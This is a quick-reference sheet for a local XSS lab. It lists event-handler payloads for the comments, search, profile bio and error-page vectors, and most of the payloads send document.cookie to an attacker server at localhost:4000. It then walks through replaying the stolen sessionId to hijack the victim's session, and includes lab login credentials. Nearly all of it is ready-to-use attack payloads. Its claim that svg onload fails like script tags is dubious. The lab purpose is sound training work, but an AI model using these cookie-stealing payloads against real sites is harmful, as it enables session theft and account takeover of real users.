# Working XSS Payloads - Quick Reference

## Important Note

**`<script>` tags DO NOT work in this lab** because the vulnerable code uses `innerHTML`, which blocks `<script>` execution for security reasons.

**You MUST use event handlers** like `onerror`, `onload`, `onfocus`, etc.

---

## Quick Test Payloads

### Test if XSS works:
```html
<img src=x onerror=alert(1)>
```

### Test with message:
```html
<img src=x onerror=alert('XSS!')>
```

### Test with iframe:
```html
<iframe src=javascript:alert(1)>
```

---

## Cookie Stealing Payloads (WORKING)

### Method 1: Image + Fetch (RECOMMENDED)
```html
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">
```

### Method 2: Image Object
```html
<img src=x onerror="new Image().src='http://localhost:4000/steal?c='+document.cookie">
```

### Method 3: Iframe + JavaScript URL
```html
<iframe src="javascript:fetch('http://localhost:4000/steal?c='+document.cookie)">
```

### Method 4: Body Onload
```html
<body onload="fetch('http://localhost:4000/steal?c='+document.cookie)">
```

### Method 5: Input Autofocus
```html
<input autofocus onfocus="fetch('http://localhost:4000/steal?c='+document.cookie)">
```

---

## Payloads by Vector

### Comments (Stored XSS)
Simply paste in the comment box:
```html
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">
```

### Search (Reflected XSS)
Type in the search box:
```html
<img src=x onerror=alert('XSS')>
```

Or for cookie stealing:
```html
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">
```

### Profile Bio (Stored XSS)
Paste in biography field:
```html
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">
```

Then, to trigger the attack:
1. Save your profile
2. Open another browser/incognito window and login with a DIFFERENT user
3. Go to "Users" tab
4. Click on the user whose bio has the XSS
5. Cookie gets stolen when the victim views your profile!

### Error Page URL (Reflected XSS)
Navigate to:
```
http://localhost:3000/error?message=<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">
```

---

## Why These Work

- **`<img src=x onerror=...>`** - The browser tries to load image "x", fails, and executes onerror event
- **`<iframe src=javascript:...>`** - Iframes can execute JavaScript via javascript: protocol
- **`<body onload=...>`** - Body executes code when page loads
- **`<input onfocus=...>`** - Input executes code when it gets focus

---

## Payloads That DON'T Work

❌ **DO NOT USE THESE:**
```html
<script>alert(1)</script>
<script>fetch(...)</script>
<svg onload=alert(1)>
```

These don't work because `<script>` tags inserted via `innerHTML` are not executed by modern browsers for security reasons.

---

## Testing Steps

1. **Test basic XSS**: `<img src=x onerror=alert(1)>`
2. **Verify you see alert**
3. **Use cookie stealing payload**: `<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">`
4. **Check attacker panel**: `http://localhost:4000/panel.html`
5. **Copy stolen sessionId**
6. **Use "Session Hijacking" tab in vulnerable app**
7. **Paste stolen sessionId and click "Hijack Session"**

---

## Complete Example

### Scenario: Steal session from Comments

1. Login to vulnerable app: `http://localhost:3000`
   - User: `admin`
   - Pass: `admin123`

2. Go to "Comments" tab

3. Post this comment:
```html
<img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">
```

4. Open attacker panel: `http://localhost:4000/panel.html`

5. See stolen cookie appear

6. Copy the `sessionId` value

7. Go to "Session Hijacking" tab in vulnerable app

8. Paste sessionId and click "Hijack Session"

9. **Success!** You're now logged in as the victim

---

## Troubleshooting

### No alert appears?
- Make sure you're using event handlers, NOT `<script>` tags
- Check browser console (F12) for errors

### Cookie not appearing in attacker panel?
- Make sure attacker server is running (`http://localhost:4000`)
- Check browser console for network errors
- Verify the payload has `fetch('http://localhost:4000/steal?c='+document.cookie)`

### Payload visible as text?
- The app is correctly vulnerable - the payload should execute, not display
- If you see the payload as text, try a different vector
